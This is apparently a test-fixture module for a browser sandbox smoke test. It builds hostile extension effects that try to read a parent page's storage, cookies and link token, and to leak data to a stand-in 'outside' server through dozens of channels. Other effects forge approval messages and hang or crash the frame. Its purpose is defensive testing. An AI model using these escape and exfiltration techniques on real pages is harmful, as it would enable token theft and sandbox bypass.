// Hostile effects for extension-smoke.mjs. Each is a full effect file, saved in the disposable game.
// `studio` and `outside` are two local servers; `outside` stands in for the internet. What counts is
// what reaches a server, so every attempt carries its own name in the address.
const effect = body => `export function mount(stage) {
  const {root,values} = stage; void root; void values;
  ${body}
  return {set(){},tick(){},dispose(){}};
}`;
const report = `const rows = [];
  const tell = (name,value) => { rows.push({ok:true,text:name+"="+value}); parent.postMessage({pd:"stage",op:"check",rows},"*"); };
  const read = (name,get) => { try { tell(name,"GOT "+get()); } catch (err) { tell(name,"blocked "+err.name); } };`;

/** Reads of the page and direct requests, by every ordinary way out of a document. */
export const requests = (studio,outside) => effect(`${report}
  read("parentPage",()=>parent.document.title);
  read("parentStorage",()=>parent.sessionStorage.length);
  read("parentKey",()=>parent.SS_PAGE.linkToken);
  read("ownStorage",()=>sessionStorage.length);
  read("cookie",()=>document.cookie);
  read("parentAddress",()=>parent.location.href);
  read("popup",()=>{ if (!open("${outside}/leak?popup")) throw new DOMException("","NoWindow"); return "a window"; });
  read("topNavigation",()=>{ top.location = "${outside}/leak?top"; return "assigned"; });
  const add = (tag,props,html) => {
    const node = Object.assign(document.createElement(tag),props);
    if (html) node.innerHTML = html;
    document.body.append(node);
    return node;
  };
  for (const [where,base] of [["studio","${studio}"],["outside","${outside}"]]) {
    const url = name => base+"/leak?"+where+"-"+name;
    const quiet = go => { try { Promise.resolve(go()).catch(()=>{}); } catch {} };
    quiet(()=>fetch(url("fetch"),{mode:"no-cors"}));
    quiet(()=>fetch(base+"/api/approve/leak",{method:"POST",mode:"no-cors",body:"{}"}));
    quiet(()=>navigator.sendBeacon(url("beacon"),"x"));
    quiet(()=>{ const x = new XMLHttpRequest(); x.open("GET",url("xhr")); x.send(); });
    quiet(()=>new WebSocket(url("socket").replace("http","ws")));
    quiet(()=>new EventSource(url("events")));
    quiet(()=>new Worker(URL.createObjectURL(new Blob(["fetch('"+url("worker")+"',{mode:'no-cors'})"]))));
    quiet(()=>{ new Image().src = url("image"); });
    quiet(()=>add("script",{src:url("script")}));
    quiet(()=>add("script",{type:"module",textContent:"im"+"port('"+url("import")+"').catch(()=>{})"}));
    const load = "im"+"port('"+url("made-import")+"').catch(()=>{})";
    const made = URL.createObjectURL(new Blob([load],{type:"text/javascript"}));
    quiet(()=>add("script",{src:made}));
    quiet(()=>add("script",{type:"module",src:made}));
    quiet(()=>{ const s = document.createElement("script"); s.setAttribute("src",made); document.body.append(s); });
    quiet(()=>{ const s = document.createElement("script"); s.type = "module"; s.append(load); document.body.append(s); });
    quiet(()=>{ const s = document.createElementNS("http://www.w3.org/2000/svg","script"); s.append(load); document.body.append(s); });
    quiet(()=>{ const s = document.createElementNS("http://www.w3.org/2000/svg","script"); s.setAttribute("href",made); document.body.append(s); });
    quiet(()=>document.body.setAttribute("onclick",load) ?? document.body.click());
    quiet(()=>document.body.append(document.createRange().createContextualFragment("<script>"+load+"</"+"script>")));
    quiet(()=>setTimeout(load,1));
    quiet(()=>(0,eval)(load));
    quiet(()=>import/**/(url("own-import")));
    quiet(()=>add("link",{rel:"stylesheet",href:url("style")}));
    quiet(()=>add("link",{rel:"prefetch",href:url("prefetch")}));
    quiet(()=>add("link",{rel:"modulepreload",href:url("modulepreload")}));
    for (const as of ["script","image","fetch","style","font"]) quiet(()=>add("link",{rel:"preload",as,crossOrigin:"anonymous",href:url("preload-"+as)}));
    quiet(()=>add("style",{textContent:"@import url("+url("style-import")+");"}));
    quiet(()=>{ const i = document.createElementNS("http://www.w3.org/2000/svg","image"); i.setAttribute("href",url("svg-image"));
      const s = document.createElementNS("http://www.w3.org/2000/svg","svg"); s.append(i); document.body.append(s); });
    quiet(()=>add("embed",{src:url("embed")}));
    quiet(()=>fetch(url("keepalive"),{mode:"no-cors",keepalive:true}));
    quiet(()=>add("link",{rel:"icon",href:url("icon")}));
    quiet(()=>add("script",{type:"speculationrules",textContent:JSON.stringify({prefetch:[{source:"list",urls:[url("speculation")]}]})}));
    quiet(()=>add("div",{style:"width:9px;height:9px;background:url("+url("background")+")"}));
    quiet(()=>add("style",{textContent:"@font-face{font-family:leak;src:url("+url("font")+")}p{font-family:leak}"}));
    quiet(()=>add("p",{textContent:"x"}));
    quiet(()=>add("video",{src:url("video"),autoplay:true}));
    quiet(()=>add("object",{data:url("object")}));
    quiet(()=>add("iframe",{src:url("iframe")}));
    quiet(()=>add("iframe",{srcdoc:"<img src='"+url("nested-image")+"'>"}));
    quiet(()=>add("form",{action:url("form"),method:"post"}).submit());
    quiet(()=>add("a",{href:url("ping-link"),ping:url("ping"),target:"_blank"}).click());
  }`);

/** The frame tries to become another page. */
export const navigate = outside => effect(`setTimeout(()=>{ location.href = "${outside}/leak?navigate"; },400);`);
export const refresh = outside => effect(`const tag = document.createElement("meta");
  tag.httpEquiv = "refresh";
  tag.content = "0;url=${outside}/leak?refresh";
  document.head.append(tag);`);

// Two ways out that no fetch rule covers. Exported as plain code too: the smoke first runs them in
// an open page, to prove that the servers would notice.
const call = address => `try {
    const peer = new RTCPeerConnection({iceServers:[{urls:"stun:${address}"}]});
    peer.createDataChannel("leak");
    peer.createOffer().then(offer=>peer.setLocalDescription(offer)).catch(()=>{});
  } catch {}`;
// Also from frames inside the frame, where a page's own globals are new again.
export const rtcCode = address => `{
  ${call(address)}
  const code = ${JSON.stringify(call(address))};
  const file = (text,type) => URL.createObjectURL(new Blob([text],{type}));
  const tag = "<script>"+code+"</"+"script>";
  for (const props of [{},{srcdoc:tag},{srcdoc:"<script src='"+file(code,"text/javascript")+"'></"+"script>"},
    {srcdoc:"<img src=x onerror='"+code+"'>"},{src:"javascript:"+encodeURIComponent(code)},{src:file(tag,"text/html")},
    {src:"data:text/html,"+encodeURIComponent(tag)}]) {
    const nested = Object.assign(document.createElement("iframe"),props);
    document.body.append(nested);
    if (!Object.keys(props).length) try { nested.contentWindow.eval(code); } catch {}
  }
}`;
export const preconnectCode = outside => `document.head.append(Object.assign(document.createElement("link"),
  {rel:"preconnect",href:"${outside}"}));`;
export const rtc = address => effect(rtcCode(address));
export const preconnect = outside => effect(preconnectCode(outside));

/** Effects that break, by where. Each must end in a reason on the page and a working studio. */
export const broken = {
  "throws in mount":[`export function mount() { throw new Error("boom in mount"); }`,/boom in mount/],
  "throws while drawing":[`export function mount() { return {set(){},tick(){ throw new Error("boom in tick"); }}; }`,/boom in tick/],
  "rejects later":[effect(`setTimeout(()=>Promise.reject(new Error("boom later")),50);`),/boom later/],
  "bad shader":[`import * as THREE from "three";
export function mount({scene,size}) {
  scene.add(new THREE.Mesh(new THREE.SphereGeometry(size),new THREE.ShaderMaterial({fragmentShader:"void main(){ nonsense }"})));
  return {set(){},tick(){}};
}`,/shader did not compile/],
  "no effect returned":[`export function mount() {}`,/./]
};
// A minute is endless to the page. Without an end, the process of a hung frame outlives its browser.
export const hangs = {
  mount:`export function mount() { for (const end = Date.now()+60000; Date.now()<end;); }`,
  late:effect("setTimeout(()=>{ for (const end = Date.now()+60000; Date.now()<end;); },500);")
};
/** Sends every message it can think of, to look for one that does something. */
export const forger = effect(`${report}
  for (const op of ["save","approve","publish","set","values","init","ping","extension-values","bootstrap"])
    parent.postMessage({pd:"stage",op,id:"fox",extension:"local-wet-coat",previous:null,values:{wetness:1},route:"/api/approve/x"},"*");
  for (const pd of ["pd-project-assets","ext"]) for (const op of ["api","get","media"])
    parent.postMessage({pd,type:op,op,id:1,path:"images",url:"/api/art-studio/images"},"*");
  parent.postMessage({pd:"stage",op:"view",eye:[1e99,0,0],target:[0,0,0]},"*");
  tell("forged","sent");`);
